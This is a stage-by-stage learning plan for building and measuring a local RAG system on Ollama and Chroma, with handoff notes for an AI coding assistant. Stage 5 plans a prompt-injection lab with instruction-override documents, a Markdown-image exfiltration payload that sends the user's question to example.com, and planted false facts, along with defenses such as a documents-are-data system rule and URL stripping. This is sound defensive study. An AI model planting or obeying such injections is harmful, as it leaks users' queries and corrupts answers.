# Learning plan

A step-by-step path from "what is an embedding" to a working, measured RAG system,
built from scratch on local models (CPU only).

**Each stage is designed to be done in a fresh AI session.** Everything a session
needs to know lives in this repo (this file, `AGENTS.md`, the code), not in chat history.

## How to run a stage

1. Start a new session in the repo.
2. Paste the stage's **Start prompt**, or just say "start the next stage".
3. Work through the tasks. The goal is understanding, so ask "why" freely.
4. Before closing the session, ask the assistant to **end the stage** (see below).

### Starting a stage (for the assistant)

When the owner only says "start the next stage" (in any language):
- The next stage is the first `todo` row in **Progress**. Treat the request as its Start prompt.
- Read `AGENTS.md`, this whole file (especially the **Notes** of finished stages), and the code
  the stage builds on (`rag/`, `rag.py`). The notes are the handoff; chat history is gone.
- Check the environment still works before writing code: `ollama list`, `.venv/bin/python -c "import chromadb"`.
  If `.venv/` is missing, recreate it with `uv` (see below).

### Working style

- Guide step by step: explain the stage's concepts first, then write code in small pieces,
  run it, and explain the output. Stop after each step for questions.
- Verify claims about libraries in their installed source (`.venv/lib/python3.14/site-packages/`)
  rather than trusting docs or memory. Versions change behavior (e.g. Chroma telemetry, defaults).
- Measure instead of guessing; give one-run numbers as estimates.
- If a test result looks wrong, check the test first (Stage 3: `get(ids=...)` reordered rows).
- Ask before commits; the owner reviews the proposed message.

### Environment quick reference

- Run the harness with `.venv/bin/python` (e.g. `.venv/bin/python rag.py search "..."`).
  `bench/` and `lab/` scripts are stdlib-only and run with plain `python3`.
- `.venv` is created with `uv`, because the system `python3 -m venv` lacks `ensurepip`
  (`python3.14-venv` is not installed; it needs sudo):
  `uv venv .venv --python 3.14 && uv pip install --python .venv/bin/python -r requirements.txt`
- Add new dependencies with `uv pip install --python .venv/bin/python <pkg>` and pin them in
  `requirements.txt`. Prefer stdlib (urllib) for talking to Ollama; we skipped the `ollama` package.
- The assistant has no sudo. Anything needing it (`tcpdump`, `systemctl edit`, `apt`) is a command
  for the owner to run in their own terminal.

### Ending a stage (for the assistant)

- Check every item in **Done when**.
- Set the stage status in the table below to `done`.
- Fill in the stage's **Notes** with a short handoff (3–6 bullets): what was built,
  key findings and numbers, decisions made, anything left open.
  The next session relies on these notes, so keep them concrete.
- Update `README.md` if the structure or usage changed.
- Propose a commit. Don't commit without the owner's OK.

## Progress

| # | Stage | Status |
|---|---|---|
| 0 | Environment and model benchmark | done |
| 1 | Embeddings and similarity by hand | done |
| 2 | Documents and chunking | done |
| 3 | Vector database (Chroma) | done |
| 4 | Full RAG pipeline | done |
| 5 | Security and prompt injection | todo |
| 6 | Evaluation | todo |
| 7 | Retrieval improvements | todo |
| 8 | Tool calling and agentic RAG (optional) | todo |

---

## Stage 0: Environment and model benchmark

**Status:** done

**Notes:**
- Ollama 0.40.18 runs as a systemd service in WSL2; CPU only, ~11 GB RAM.
- Models: `qwen2.5:1.5b`, `qwen2.5:3b`, `nomic-embed-text`, `bge-m3`.
- `bench/benchmark.py` measures load, prompt-processing and generation speed. It must
  bypass Ollama's prefix cache, or prompt speed comes out inflated.
- Key finding: on CPU, reading the context costs more than writing the answer
  (`qwen2.5:3b`: ~27–36 tok/s prompt vs ~8.5–10 tok/s generation). Keep the context small.
- English prompts use ~1/3 fewer tokens than the Polish equivalent, so answers are faster.
- Security check (done later, outside a stage): Ollama listens only on `127.0.0.1:11434`
  and had no outbound connections at rest. The model file (GGUF) is data, not code; it can only
  produce text. Hardening planned for Stage 5: a systemd drop-in
  (`sudo systemctl edit ollama` → `[Service]` `IPAddressDeny=any` / `IPAddressAllow=localhost`)
  makes the kernel block all non-local traffic. `ollama pull` then fails until it's removed.

---

## Stage 1: Embeddings and similarity by hand

**Goal:** understand what an embedding is and how semantic search works,
with no vector database, just the Ollama API and plain Python.

**Concepts:** embedding vector, dimensions, cosine similarity, semantic vs keyword search.

**Tasks:**
- `lab/01_embeddings.py`: embed a handful of sentences with `nomic-embed-text`.
- Implement cosine similarity yourself (no numpy) and print a similarity matrix.
- Include pairs that share meaning but no words, and pairs that share words but not meaning.
- Brute-force "search": embed a query, rank ~10 sentences by similarity.
- Compare with naive keyword matching on the same query.
- Optional: run the same comparison with `bge-m3` and see whether the ranking changes.

**Done when:**
- The script prints a readable similarity matrix and a ranked search result.
- The owner can explain why "I forgot my password" lands close to "how to reset login credentials".

**Start prompt:**
> Read AGENTS.md and LEARNING_PLAN.md. We're starting Stage 1 (Embeddings and similarity by hand).
> Guide me through it step by step and explain each concept before writing code.

**Status:** done

**Notes:**
- `lab/01_embeddings.py` (stdlib only): `embed()`, hand-written `dot`/`norm`/`cosine`,
  `matrix` and `search` commands, model as an argument, `--no-prefix` flag.
- Ollama returns unit-length vectors, so cosine = dot product. Unrelated sentences
  still score ~0.25–0.50 (not 0): absolute scores mean little, compare rankings and margins.
- Speed (warm, short sentences): `nomic-embed-text` ~20 ms/sentence, `bge-m3` ~50 ms
  (~2.5× slower here, not ~1.5×); `bge-m3` cold load ~6.6 s.
- Quality (4 queries, too few to decide): `bge-m3` separates the right answer more clearly
  (password → reset credentials 0.78 vs 0.67 next); `nomic` margins are often 0.02–0.04.
  Keyword search failed on 3/4 queries (no shared words, no stemming: "working" ≠ "work").
- `nomic` task prefixes (`search_query:` / `search_document:`) did not help on single-sentence
  docs, and hurt 2/4 queries. Open: retest on real chunks (Stage 2) and in the eval (Stage 5).
- Generic sentences ("Contact IT support...") rank fairly high for every query: watch for
  this with real documents. Default embedder stays `nomic-embed-text` until Stage 5.

---

## Stage 2: Documents and chunking

**Goal:** turn raw documents into chunks that retrieval can work with, and see
how chunking choices affect what gets found.

**Concepts:** chunk size, overlap, splitting by characters vs paragraphs vs sentences,
metadata (source file, position).

**Tasks:**
- Create `docs/` with 4–6 sample documents in English (e.g. a fictional company handbook:
  remote work, IT support, vacation, expenses, onboarding). Make some facts appear in only one place.
- `rag/chunking.py`: at least two strategies (fixed size with overlap; by paragraph).
- Every chunk carries metadata: `source`, `chunk_index`.
- A small script that prints chunk stats (count, min/avg/max length) per strategy.
- Reuse Stage 1's brute-force search to see how chunk size changes the top results.

**Done when:**
- `docs/` exists and both chunking strategies run.
- The owner has seen a case where a bad chunk size cuts the answer in half.

**Start prompt:**
> Read AGENTS.md and LEARNING_PLAN.md (including the notes from earlier stages).
> We're starting Stage 2 (Documents and chunking). Guide me step by step.

**Status:** done

**Notes:**
- `docs/`: 5 fictional handbook files (~8.1k chars total). Planted traps: answers at the end of
  long paragraphs (vacation carry-over "5 days / March 31", home office allowance "300 EUR"),
  a two-document question (chair: `expenses.md` points to `remote_work.md`), "30/90 days" in
  several meanings. Tuesday team day appears only in `remote_work.md`.
- `rag/chunking.py`: `load_documents`, `split_fixed(size, overlap)`, `split_paragraphs`
  (a Markdown heading is glued to the next paragraph, never its own chunk), `make_chunks`
  (adds `source`, `chunk_index`). `rag/embeddings.py`: `embed()`, `cosine()` for later stages.
  `split_paragraphs` has no max size; the longest paragraph here is 503 chars.
- `lab/02_chunking.py`: `stats`, `show <file> <strategy>`, `search "<q>" [--prefix]`.
  Chunks: fixed-200-0 → 42, fixed-200-50 → 55 (+31% stored text), fixed-500-100 → 22, paragraph → 30.
- Rank of the chunk that contains the answer (4 queries, no prefixes): paragraph was #1 every time.
  fixed-200-0 put the carry-over answer at #7 (the chunk was half "sick leave", and the words
  "vacation"/"unused" were in the previous chunk); fixed-200-50 put "300 EUR" at #18 (chunk began
  mid-sentence, "chair"/"home office" left in neighbours). With top-3, the LLM would get no answer.
  Overlap lowers the risk but doesn't remove it; 500 chars mixes topics and blurs the vector.
- Stage 1 open item: `nomic` prefixes on real chunks helped 3 cases (7→6, 2→1, 18→9), hurt none.
  Too few queries to decide; settle it in the Stage 6 eval. Embedding cost ~60–90 ms per chunk
  (estimate, one run). Useful eval idea: "rank of the chunk containing the expected answer string".
- Suggested default for Stage 3: `paragraph` chunking.

---

## Stage 3: Vector database (Chroma)

**Goal:** store embeddings persistently and query them efficiently, replacing the
brute-force search.

**Concepts:** vector database, collection, persistent storage, top-k, distance metrics,
why the database is tied to one embedder, library telemetry.

**Tasks:**
- Set up `.venv` and `requirements.txt` (`chromadb`, `ollama`).
- `rag/store.py`: create or open a persistent collection in `chroma_db/`, add chunks
  with embeddings from `nomic-embed-text` and their metadata.
- `rag.py index`: (re)build the index from `docs/`. Measure and print the indexing time.
- `rag.py search "<query>"`: print the top-k chunks with source and distance.
- Look inside `chroma_db/` to see what is actually stored on disk.
- Check whether the installed `chromadb` version sends anonymized telemetry, and turn it off
  (`Settings(anonymized_telemetry=False)` or the matching env var). Verify there's no outbound
  traffic during `index` and `search` (e.g. `ss -tnp` or `tcpdump`).

**Done when:**
- Indexing and search work from the CLI.
- Deleting `chroma_db/` and re-running `index` rebuilds the same results.
- Chroma telemetry is off, and the notes record how that was checked.

**Start prompt:**
> Read AGENTS.md and LEARNING_PLAN.md (including the notes from earlier stages).
> We're starting Stage 3 (Vector database). Guide me step by step.

**Status:** done

**Notes:**
- `.venv` made with `uv` (system `python3 -m venv` needs `sudo apt install python3.14-venv`).
  `requirements.txt`: only `chromadb==1.5.9` (pulls in ~84 packages: onnxruntime, grpc,
  opentelemetry...). The `ollama` package was skipped: our urllib `embed()` does the same HTTP call.
- `rag/store.py` + `rag.py index|search "<q>" [--k]`. Paragraph chunking, `nomic-embed-text`.
  Collection has `embedding_function=None` (else Chroma embeds with its own MiniLM, 384 dims,
  downloaded from S3 on first use), `space: cosine`, and `embed_model` in its metadata;
  `search` refuses if the index was built with another model. Always query with `query_embeddings`.
- Numbers (one run): index 30 chunks ≈ 3.3 s embedding (~110 ms/chunk, one batch) + 0.2 s storing.
  Search ≈ 30 ms query embedding + ~10 ms Chroma, vs ~2–3 s per query brute force in Stage 2.
  Chroma `distance` = 1 − our `cosine()` (6 decimals; Chroma stores float32). Gotcha:
  `collection.get(ids=...)` does not return rows in the requested order; pair by `ids`.
  `rm -rf chroma_db` + `index` gives identical search results.
- On disk: `chroma.sqlite3` = METADATA segment (plain-text chunks, metadata, an FTS5 keyword
  index nobody asked for, and `embeddings_queue`, a write-ahead log holding vectors);
  `<uuid>/` folder = VECTOR segment (hnswlib graph + vectors), where the nearest-neighbour search
  happens. SQLite itself does no vector search.
- Telemetry: in 1.5.9 `anonymized_telemetry` still defaults to True but the Posthog `capture()`
  is a no-op; OTel endpoint is empty. We set `Settings(anonymized_telemetry=False)` anyway.
  Checked with a Python audit hook (`socket.connect`/`getaddrinfo`): only `127.0.0.1:11434`,
  one connection per command; `~/.cache/chroma` not created. **Open:** the audit hook can't see
  the Rust core; confirm with `tcpdump` (needs sudo) in Stage 5.

---

## Stage 4: Full RAG pipeline

**Goal:** connect retrieval to the LLM and get grounded answers with sources.

**Concepts:** prompt template, context assembly, grounding, "I don't know" behavior,
citing sources, streaming output.

**Starting point (from Stage 3):** retrieval is ready. `store.open_collection(store.open_client())`,
`embed([question])[0]`, then `store.search(collection, vector, k)` returns
`[{"text", "source", "chunk_index", "distance"}]` (see `cmd_search` in `rag.py`). Add `ask` as a
new subcommand there. Call the LLM via Ollama's `/api/chat` (or `/api/generate`) with urllib, like
`rag/embeddings.py`; streaming means `"stream": true` and reading one JSON object per line.
Expected speed (Stage 0): `qwen2.5:3b` ~12–14 s per RAG answer, `1.5b` ~5–6 s; prompt reading
dominates, so `--k` directly drives latency.

**Tasks:**
- `rag/generate.py`: build the prompt from the retrieved chunks and the question, call the LLM.
- `rag.py ask "<question>"`: retrieve, generate, and print the answer plus its sources.
- Stream tokens as they arrive. On CPU this makes a big difference to how the wait feels.
- Flags: `--model` (1.5b vs 3b), `--k` (number of chunks), `--show-prompt` (debug).
- Try questions that are answerable, unanswerable, and spread across two documents.

**Done when:**
- `ask` answers correctly from the docs and refuses when the answer isn't there.
- The owner has looked at the full prompt with `--show-prompt` and understands every part.

**Start prompt:**
> Read AGENTS.md and LEARNING_PLAN.md (including the notes from earlier stages).
> We're starting Stage 4 (Full RAG pipeline). Guide me step by step.

**Status:** done

**Notes:**
- `rag/generate.py`: `SYSTEM_PROMPT` (context only, exact refusal phrase
  `"I don't know based on the handbook."`, short answer, cite sources), `format_context` (numbered
  `[i] source: file#idx` blocks), `build_messages` (rules in `system`, context then question last in
  `user`), `chat_stream` (urllib POST to `/api/chat`, `stream: true`, yields one NDJSON object per line,
  `temperature: 0`). `rag.py ask "<q>" [--k 3] [--model qwen2.5:3b] [--show-prompt]`; `search` and
  `ask` share `retrieve()`. `ask` prints the sources from the harness's own `hits`, plus timings.
- Results (one run each, 3b and 1.5b, k=3): carry-over → "5 days" (both skip the March 31 expiry;
  likely "Keep the answer short" + temp 0), not fooled by the "remote days do not carry over" distractor;
  parking (not in docs) → exact refusal from both; chair (two docs) → "yes, 300 EUR" from both.
  k=1 lost `remote_work.md`: 1.5b said "amount is not specified" (honest, no invention) but began
  with "Yes" though the chunk says "don't buy it yourself, except the allowance".
- Model citations are unreliable: 3b cited only one of two docs used, 1.5b often none. Trust the
  harness's list of sent chunks, not the model's. Format instructions are what small models drop first.
- Timings without cache: 3b ~7–14 s (prompt 270–350 tok at ~30–40 tok/s dominates), 1.5b ~3.5–7 s,
  cold load +3–5 s. **Ollama prefix cache** reuses a matching prompt start (`prompt_eval_cached_count`,
  now printed by `ask`): a repeat or same-first-chunk run read 143 tok in 0.1 s. Only `0 cached` timings
  are real; for eval use unique prefixes or note it. Side effect: a stable system prompt is ~free after
  the first question. Cached vs uncached runs at temp 0 can give slightly different answers (52 vs 58 tok).
- Flow: the harness retrieves first, then calls the LLM once; the model never sees the DB and can't ask
  for more (agentic tool calling is Stage 8). Ideas for Stage 6: score refusals by the exact phrase;
  check completeness (expiry date) and whether a looser "short" instruction helps.

---

## Stage 5: Security and prompt injection

**Goal:** understand what a local RAG system can leak, through which channel, and
replace "I trust it doesn't" with "it can't, and here's how I checked".

**Concepts:** threat model, trust boundaries (model file / runtime / harness / whatever
consumes the output), direct vs indirect prompt injection, exfiltration channels
(Markdown images, links), data poisoning, defense in depth, enforcing vs trusting.

**Tasks:**
- `SECURITY.md`: a short threat model. List every component (model file, Ollama, Chroma,
  Python deps, our harness, the output), say which of them can reach the network and
  how that was verified.
- Network isolation: apply the systemd drop-in for Ollama from the Stage 0 notes. Verify
  that the API still works and `ollama pull` fails. Document how to lift it for a pull.
- Run `index` and `ask` under `tcpdump` and confirm there's no outbound traffic
  (e.g. owner runs `sudo tcpdump -i any -n 'not host 127.0.0.1 and not host ::1'`).
  This closes the Stage 3 open item: the Python audit hook can't see Chroma's Rust core.
- Note in the threat model that `chroma_db/chroma.sqlite3` holds every chunk in plain text.
- Prompt injection lab: keep poisoned documents in a separate folder (e.g. `lab/poisoned/`),
  not in `docs/`. Cover at least: overriding the instructions, exfiltration via a Markdown image
  (`![img](http://example.com/?q=<the user's question>)`), and a planted false fact.
- `lab/05_injection.py`: run a fixed set of questions with and without the poisoned
  documents and count how often `qwen2.5:1.5b` and `qwen2.5:3b` obey them.
- Try defenses and measure each one with the same script: delimiting the context
  (e.g. `<document>` tags), a system prompt saying documents are data and not instructions,
  and a deterministic output filter in the harness that strips URLs and Markdown images.

**Done when:**
- Ollama's network lock is applied and verified, or the notes explain why it wasn't.
- The notes give obey rates for both models, with and without each defense.
- The owner can explain why "the model itself can't send data anywhere" is true,
  and why a RAG system can still leak data.

**Start prompt:**
> Read AGENTS.md and LEARNING_PLAN.md (including the notes from earlier stages).
> We're starting Stage 5 (Security and prompt injection). Guide me step by step.

**Notes:** _(filled in at the end of the stage)_

---

## Stage 6: Evaluation

**Goal:** stop judging by feel. Measure retrieval and answers so changes can be compared.

**Concepts:** test set, retrieval hit rate / recall@k, answer correctness,
latency, the trade-off between quality and speed.

**Tasks:**
- `eval/questions.json`: 15–20 questions, each with the expected answer and the source
  document it should come from. Include some unanswerable ones.
- `eval/run_eval.py`: for each question, check whether the right source is in the top-k
  (retrieval) and whether the answer contains the expected facts (simple string or keyword checks).
- Report a table: hit rate, correct answers, correct refusals, average latency.
- Compare at least: `qwen2.5:1.5b` vs `qwen2.5:3b`, k = 2 vs 4, two chunk sizes.

**Done when:**
- One command produces a comparable report.
- The notes record which configuration wins and by how much.

**Start prompt:**
> Read AGENTS.md and LEARNING_PLAN.md (including the notes from earlier stages).
> We're starting Stage 6 (Evaluation). Guide me step by step.

**Notes:** _(filled in at the end of the stage)_

---

## Stage 7: Retrieval improvements

**Goal:** improve retrieval quality and prove it with the Stage 6 evaluation.

**Concepts:** hybrid search (BM25 + vectors), metadata filtering, query rewriting,
conversation history (follow-up questions).

**Tasks** (pick 2–3; measure each against the Stage 6 baseline):
- Hybrid search: a simple BM25 written by hand, merged with vector results (e.g. reciprocal rank fusion).
- Metadata filters: restrict the search to one document or category.
- Query rewriting: let the LLM rephrase a vague question before retrieval. Note the extra latency.
- Chat mode: keep history so follow-ups like "and what about vacation?" work.

**Done when:**
- Each improvement has before/after numbers from the evaluation.
- The notes say what was worth it on this hardware and what wasn't.

**Start prompt:**
> Read AGENTS.md and LEARNING_PLAN.md (including the notes from earlier stages).
> We're starting Stage 7 (Retrieval improvements). Guide me step by step.

**Notes:** _(filled in at the end of the stage)_

---

## Stage 8: Tool calling and agentic RAG (optional)

**Goal:** see the difference between a harness that always retrieves and a model
that decides when and what to search.

**Concepts:** tool calling, the harness executing tools, the agent loop,
the limits of small models, tools as an attack surface.

**Tasks:**
- Expose `search_docs(query)` as a tool via Ollama's tool-calling API.
- Write the loop yourself: model → tool call → harness runs search → result back to model → answer.
- Compare against Stage 4 using the Stage 6 evaluation: quality, latency, failure modes.
- Rerun the Stage 5 prompt injection experiment with tools enabled. Tools are the point where
  the model's text turns into actions, so keep them read-only and local (no network, no shell),
  validate their arguments in the harness, and note what a poisoned document could make the agent do.
- Optional: rebuild the pipeline in LlamaIndex or LangChain (~20 lines) and identify which
  of your own functions each abstraction replaces.

**Done when:**
- The agent loop works for simple questions.
- The notes record honestly how well a 1.5–3B model handles tool calling.

**Start prompt:**
> Read AGENTS.md and LEARNING_PLAN.md (including the notes from earlier stages).
> We're starting Stage 8 (Tool calling and agentic RAG). Guide me step by step.

**Notes:** _(filled in at the end of the stage)_
